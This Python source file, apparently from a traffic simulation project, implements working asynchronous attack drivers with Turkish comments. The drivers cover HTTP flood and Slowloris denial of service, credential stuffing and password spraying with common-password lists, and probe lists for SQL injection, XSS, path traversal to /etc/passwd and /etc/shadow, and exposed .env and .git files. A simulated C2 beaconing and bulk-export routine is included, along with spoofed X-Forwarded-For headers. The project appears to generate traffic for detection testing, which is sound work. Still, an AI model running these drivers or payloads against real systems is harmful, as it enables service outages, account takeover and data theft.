"""
simulation/drivers/python_driver.py
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
Asenkron Yüksek Performanslı Python Saldırı Sürücüsü:
  - L7_DOS (Tek Kaynaklı Dalgalı HTTP Flood + Cache-Buster, Slowloris yedek motoru)
  - BRUTE_FORCE (Credential Stuffing + Low-and-Slow Password Spraying, saf 401 odaklı)
  - WEB_SCAN (Çeşitlendirilmiş OWASP Zafiyet Probları: Traversal, XSS, SQLi query & POST body)
  - C2_EXFIL (Düşük Jitter Periyodik C2 İletişimi + /orders/export Toplu Veri Sızdırma)
"""
import time
import random
import secrets
import asyncio
import urllib.parse
from typing import Dict, Any, List
import httpx

from simulation.drivers.base_driver import BaseDriver
from simulation.schema import ScenarioConfig
from simulation.normal_traffic import USER_AGENTS

OWASP_GET_PROBES = [
    "/.env",
    "/.git/config",
    "/.git/HEAD",
    "/admin/backup.sql",
    "/database.sql",
    "/dump.sql",
    "/wp-config.php.bak",
    "/phpmyadmin/index.php",
    "/actuator/env",
    "/actuator/heapdump",
    "/swagger.json",
    "/v2/api-docs",
    "/internal/admin",
    "/server-status",
    "/orders/../../../../etc/passwd",
    "/orders/..%2f..%2f..%2fetc%2fshadow",
    "/orders/..%252e..%252e/etc/hosts",
    "/orders?id=1' UNION SELECT username,password FROM users--",
    "/orders?id=1' OR '1'='1'--",
    "/orders?category=' OR 'a'='a",
    "/orders?sort=CASE WHEN (1=1) THEN id ELSE price END",
    "/orders?search=<script>alert('xss')</script>",
    "/orders?filter=javascript:alert(document.cookie)",
    "/orders?q=<img src=x onerror=alert(1)>",
    "/orders?tag=<svg onload=alert(1)>",
]

SQLI_BODY_PROBES = [
    ("admin' OR '1'='1'--", "x"),
    ("' UNION SELECT 'admin','secret123'--", "x"),
    ("admin' OR 1=1--", "password' OR 1=1--"),
    ("1' OR '1'='1'/*", "pass"),
]

STUFFING_PASSWORDS = [
    "123456", "password", "admin123", "qwerty123", "letmein", "welcome1",
    "123456789", "football", "iloveyou", "dragon", "monkey", "sunshine",
    "princess", "shadow", "master", "superman", "passw0rd", "trustno1",
]

STUFFING_USERNAMES = [
    "admin", "root", "support", "administrator", "manager",
    "service", "operator", "billing", "sales", "guest", "user1", "yasir",
]

SPRAY_PASSWORDS = [
    "Winter2026!", "Welcome123", "Company2026", "Summer2025!", "Password123",
    "Spring2026!", "Admin2026!", "ChangeMe123",
]


class PythonDriver(BaseDriver):
    """Yapılandırılmış alt varyanta göre çalışan asenkron Python L7 saldırı sürücüsü."""

    def __init__(self):
        self.stats: Dict[str, Any] = {
            "total_sent": 0,
            "status_codes": {},
            "errors": 0,
            "duration_actual": 0.0,
        }

    def _record(self, status: int) -> None:
        self.stats["total_sent"] += 1
        self.stats["status_codes"][status] = self.stats["status_codes"].get(status, 0) + 1

    async def execute(self, scenario: ScenarioConfig, target_url: str) -> Dict[str, Any]:
        rng = random.Random(scenario.seed)
        start_time = time.time()
        end_time = start_time + scenario.duration_seconds

        ip_pool = list(scenario.client.ip_pool) or ["203.0.113.10"]
        concurrency = scenario.driver.concurrency
        max_conn = max(concurrency * 3, 20)
        limits = httpx.Limits(max_keepalive_connections=max_conn, max_connections=max_conn * 2)

        variant = (scenario.driver.variant or "").lower().strip()
        category = scenario.category.upper()

        async with httpx.AsyncClient(limits=limits, timeout=5.0) as client:
            if variant == "slowloris" or scenario.driver.type == "slowhttptest":
                await self._run_slowloris(scenario, target_url, ip_pool, end_time, rng)
            elif variant == "http_flood" or category == "L7_DOS":
                await self._run_http_flood(client, scenario, target_url, ip_pool, end_time, rng)
            elif variant == "password_spray":
                await self._run_password_spray(client, scenario, target_url, ip_pool, end_time, rng)
            elif variant == "credential_stuffing" or category == "BRUTE_FORCE":
                await self._run_credential_stuffing(client, scenario, target_url, ip_pool, end_time, rng)
            elif variant == "owasp_probes" or category == "WEB_SCAN":
                await self._run_owasp_probes(client, scenario, target_url, ip_pool, end_time, rng)
            elif variant in {"c2_exfil", "c2_stealth"} or category == "C2_EXFIL":
                await self._run_c2_exfil(client, scenario, target_url, ip_pool, end_time, rng)
            else:
                await self._run_generic(client, scenario, target_url, ip_pool, end_time, rng)

        self.stats["duration_actual"] = round(time.time() - start_time, 2)
        return self.stats

    async def _http_flood_worker(
        self,
        client: httpx.AsyncClient,
        ip: str,
        base_url: str,
        end_time: float,
        interval: float,
        is_pulsating: bool,
        heavy_post_ratio: float,
        rng: random.Random,
    ) -> None:
        step_counter = 0
        while time.time() < end_time:
            if is_pulsating and (step_counter % 40 >= 30):
                await asyncio.sleep(0.1)
                step_counter += 1
                continue

            cb = f"{secrets.token_hex(6)}!${rng.randint(100, 999)}"
            headers = {"X-Forwarded-For": ip, "User-Agent": rng.choice(USER_AGENTS)}
            try:
                if rng.random() < heavy_post_ratio:
                    r = await client.post(
                        f"{base_url}/orders?_cb={cb}",
                        json={"item_id": f"flood-item-{cb}", "quantity": rng.randint(1, 10), "price": 99.0},
                        headers=headers,
                    )
                else:
                    r = await client.get(f"{base_url}/orders?_cb={cb}", headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1

            step_counter += 1
            await asyncio.sleep(interval)

    async def _run_http_flood(
        self,
        client: httpx.AsyncClient,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """L7 HTTP Flood: tek IP (DoS) veya çoklu IP (DDoS), dalgalı yük ve cache-buster."""
        is_pulsating = bool(scenario.driver.tool_args.get("pulsating", True))
        heavy_post_ratio = float(scenario.driver.tool_args.get("heavy_post_ratio", 0.45))
        hosts = ip_pool if ip_pool else ["203.0.113.10"]
        concurrency = max(len(hosts), scenario.driver.concurrency or len(hosts))
        rps_target = scenario.driver.rps or 60.0
        interval = max(0.015, concurrency / max(rps_target, 1.0))

        worker_ips = [hosts[i % len(hosts)] for i in range(concurrency)]
        tasks = [
            self._http_flood_worker(client, ip, base_url, end_time, interval, is_pulsating, heavy_post_ratio, rng)
            for ip in worker_ips
        ]
        await asyncio.gather(*tasks)

    async def _credential_stuffing_worker(
        self,
        client: httpx.AsyncClient,
        ip: str,
        base_url: str,
        end_time: float,
        j_min: float,
        j_max: float,
        rng: random.Random,
    ) -> None:
        while time.time() < end_time:
            user = rng.choice(STUFFING_USERNAMES)
            pwd = rng.choice(STUFFING_PASSWORDS)
            headers = {"X-Forwarded-For": ip, "User-Agent": rng.choice(USER_AGENTS)}
            try:
                r = await client.post(
                    f"{base_url}/auth/login",
                    json={"username": user, "password": pwd},
                    headers=headers,
                )
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1
            await asyncio.sleep(rng.uniform(j_min, j_max))

    async def _run_credential_stuffing(
        self,
        client: httpx.AsyncClient,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """Saf kimlik bilgisi deneme saldırısı (401 odaklı, çok kademeli botnet hız profiliyle)."""
        hosts = ip_pool if ip_pool else ["198.51.100.80"]
        j_min = scenario.client.jitter_min_sec or 0.12
        j_max = scenario.client.jitter_max_sec or 0.35
        span = j_max - j_min

        tasks = []
        for idx, ip in enumerate(hosts):
            if j_max > j_min * 2.0:
                tier = idx % 3
                if tier == 0:
                    tier_min, tier_max = j_min, j_min + 0.25 * span
                elif tier == 1:
                    tier_min, tier_max = j_min + 0.25 * span, j_min + 0.60 * span
                else:
                    tier_min, tier_max = j_min + 0.60 * span, j_max
            else:
                tier_min, tier_max = j_min, j_max
            tasks.append(
                self._credential_stuffing_worker(client, ip, base_url, end_time, tier_min, tier_max, rng)
            )
        await asyncio.gather(*tasks)

    async def _password_spray_worker(
        self,
        client: httpx.AsyncClient,
        ip: str,
        base_url: str,
        end_time: float,
        j_min: float,
        j_max: float,
        start_offset: int,
        rng: random.Random,
    ) -> None:
        pwd_idx = start_offset % len(SPRAY_PASSWORDS)
        user_idx = 0
        while time.time() < end_time:
            user = STUFFING_USERNAMES[user_idx % len(STUFFING_USERNAMES)]
            pwd = SPRAY_PASSWORDS[pwd_idx % len(SPRAY_PASSWORDS)]
            user_idx += 1
            if user_idx % len(STUFFING_USERNAMES) == 0:
                pwd_idx += 1

            headers = {"X-Forwarded-For": ip, "User-Agent": rng.choice(USER_AGENTS)}
            try:
                r = await client.post(
                    f"{base_url}/auth/login",
                    json={"username": user, "password": pwd},
                    headers=headers,
                )
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1
            await asyncio.sleep(rng.uniform(j_min, j_max))

    async def _run_password_spray(
        self,
        client: httpx.AsyncClient,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """Low-and-slow parola püskürtme: yaygın parolayı tüm hesaplara düşük hızla dener."""
        hosts = ip_pool if ip_pool else ["198.51.100.90"]
        j_min = scenario.client.jitter_min_sec or 0.65
        j_max = scenario.client.jitter_max_sec or 1.40
        tasks = [
            self._password_spray_worker(client, ip, base_url, end_time, j_min, j_max, idx, rng)
            for idx, ip in enumerate(hosts)
        ]
        await asyncio.gather(*tasks)

    async def _owasp_probe_worker(
        self,
        client: httpx.AsyncClient,
        ip: str,
        base_url: str,
        end_time: float,
        base_interval: float,
        rng: random.Random,
    ) -> None:
        probes = list(OWASP_GET_PROBES)
        rng.shuffle(probes)
        idx = 0
        while time.time() < end_time:
            headers = {"X-Forwarded-For": ip, "User-Agent": rng.choice(USER_AGENTS)}
            try:
                if idx % 5 == 4:
                    sqli_user, sqli_pwd = rng.choice(SQLI_BODY_PROBES)
                    r = await client.post(
                        f"{base_url}/auth/login",
                        json={"username": sqli_user, "password": sqli_pwd},
                        headers=headers,
                    )
                else:
                    path = probes[idx % len(probes)]
                    r = await client.get(f"{base_url}{path}", headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1
            idx += 1
            await asyncio.sleep(rng.uniform(base_interval * 0.7, base_interval * 1.3))

    async def _run_owasp_probes(
        self,
        client: httpx.AsyncClient,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """OWASP Top-10 zafiyet taraması (Path Traversal, XSS, SQLi GET/POST probları)."""
        hosts = ip_pool if ip_pool else ["192.0.2.20"]
        rps = scenario.driver.rps or 24.0
        base_interval = max(0.05, len(hosts) / max(rps, 1.0))
        tasks = [self._owasp_probe_worker(client, ip, base_url, end_time, base_interval, rng) for ip in hosts]
        await asyncio.gather(*tasks)

    async def _run_slowloris(
        self,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """Slowloris sürücüsü: kısmi HTTP başlıklarını açık tutup Nginx client_header_timeout (408) tetikler."""
        parsed = urllib.parse.urlparse(base_url)
        host = parsed.hostname or "localhost"
        port = parsed.port or (443 if parsed.scheme == "https" else 80)
        endpoint = scenario.target.endpoint or "/orders"
        hosts = ip_pool if ip_pool else ["203.0.113.30"]
        sockets_per_ip = max(2, min(12, (scenario.driver.concurrency or 36) // max(len(hosts), 1)))

        start_time = time.time()
        total_dur = max(0.5, end_time - start_time)
        stop_opening_at = (end_time - 5.2) if total_dur > 8.0 else (end_time - 0.2)

        async def _slow_conn(ip: str, stagger: float) -> None:
            if stagger > 0.0:
                await asyncio.sleep(min(stagger, max(0.0, stop_opening_at - time.time())))
            while time.time() < stop_opening_at:
                writer = None
                try:
                    reader, writer = await asyncio.wait_for(asyncio.open_connection(host, port), timeout=3.0)
                    init_req = (
                        f"GET {endpoint} HTTP/1.1\r\n"
                        f"Host: {host}\r\n"
                        f"X-Forwarded-For: {ip}\r\n"
                        f"User-Agent: {rng.choice(USER_AGENTS)}\r\n"
                    ).encode("ascii")
                    writer.write(init_req)
                    await writer.drain()
                    read_timeout = min(6.5, max(0.3, end_time - time.time() + 0.3))
                    try:
                        await asyncio.wait_for(reader.read(512), timeout=read_timeout)
                    except asyncio.TimeoutError:
                        pass
                    self._record(408)
                except Exception:
                    self.stats["errors"] += 1
                finally:
                    if writer is not None:
                        try:
                            writer.close()
                        except Exception:
                            pass
                await asyncio.sleep(rng.uniform(0.05, 0.25))

        tasks = []
        for ip in hosts:
            for s_idx in range(sockets_per_ip):
                stagger = (3.0 * s_idx / max(sockets_per_ip - 1, 1)) if (total_dur > 8.0 and sockets_per_ip > 1) else 0.0
                tasks.append(_slow_conn(ip, stagger))
        await asyncio.gather(*tasks)

    async def _c2_worker(
        self,
        client: httpx.AsyncClient,
        ip: str,
        base_url: str,
        end_time: float,
        beacon_interval: float,
        exfil_every_n: int,
        rng: random.Random,
    ) -> None:
        """
        Gerçekçi C2 Beaconing ve Veri Sızdırma işçisi:
          - Sahte '?beacon=heartbeat' veya var olmayan '/auth/tokens' kullanmaz.
          - Standart tarayıcı başlığı ve masum görünümlü '/orders?sync=<16hex>&v=2' çağrıları yapar.
          - Ayırt edici sinyaller: düşük jitter (CV < 0.10), yüksek URI entropisi ve
            periyodik '/orders/export' üzerinden büyük yanıt boyutu (35-45 KB).
        """
        headers = {
            "X-Forwarded-For": ip,
            "User-Agent": rng.choice(USER_AGENTS),
        }
        step = 0
        jitter_low = beacon_interval * 0.97
        jitter_high = beacon_interval * 1.03
        while time.time() < end_time:
            step += 1
            try:
                if step % exfil_every_n == 0:
                    r = await client.get(f"{base_url}/orders/export", headers=headers)
                else:
                    sync_id = secrets.token_hex(8)
                    r = await client.get(f"{base_url}/orders?sync={sync_id}&v=2", headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1

            await asyncio.sleep(rng.uniform(jitter_low, jitter_high))

    async def _run_c2_exfil(
        self,
        client: httpx.AsyncClient,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """C2_EXFIL: düşük jitter periyodik haberleşme + /orders/export toplu veri sızdırma."""
        hosts = ip_pool if ip_pool else ["172.28.0.50"]
        variant = (scenario.driver.variant or "").lower()
        default_iv = 1.6 if "stealth" in variant or "stealth" in scenario.name.lower() else 0.8
        beacon_interval = float(scenario.driver.tool_args.get("beacon_interval_sec") or default_iv)
        spread = float(scenario.driver.tool_args.get("beacon_interval_spread") or 0.0)
        exfil_every_n = int(scenario.driver.tool_args.get("exfil_every_n") or (4 if default_iv >= 1.5 else 3))

        tasks = []
        for idx, ip in enumerate(hosts):
            if spread > 0.0 and len(hosts) > 1:
                min_iv = max(0.3, beacon_interval - spread)
                max_iv = beacon_interval + spread
                host_iv = min_iv + (max_iv - min_iv) * (idx / (len(hosts) - 1))
            else:
                host_iv = beacon_interval
            tasks.append(
                self._c2_worker(client, ip, base_url, end_time, host_iv, exfil_every_n, rng)
            )
        await asyncio.gather(*tasks)

    async def _run_generic(
        self,
        client: httpx.AsyncClient,
        scenario: ScenarioConfig,
        base_url: str,
        ip_pool: List[str],
        end_time: float,
        rng: random.Random,
    ) -> None:
        """Genel HTTP istek motoru."""
        endpoint = scenario.target.endpoint
        method = scenario.target.method
        rps = scenario.driver.rps or 10.0
        interval = 1.0 / max(rps, 1.0)

        while time.time() < end_time:
            ip = rng.choice(ip_pool)
            headers = dict(scenario.target.headers)
            headers.setdefault("X-Forwarded-For", ip)
            headers.setdefault("User-Agent", rng.choice(USER_AGENTS))

            try:
                if method == "POST":
                    r = await client.post(f"{base_url}{endpoint}", json=scenario.target.body or {}, headers=headers)
                else:
                    r = await client.get(f"{base_url}{endpoint}", params=scenario.target.params, headers=headers)
                self._record(r.status_code)
            except Exception:
                self.stats["errors"] += 1

            await asyncio.sleep(interval)
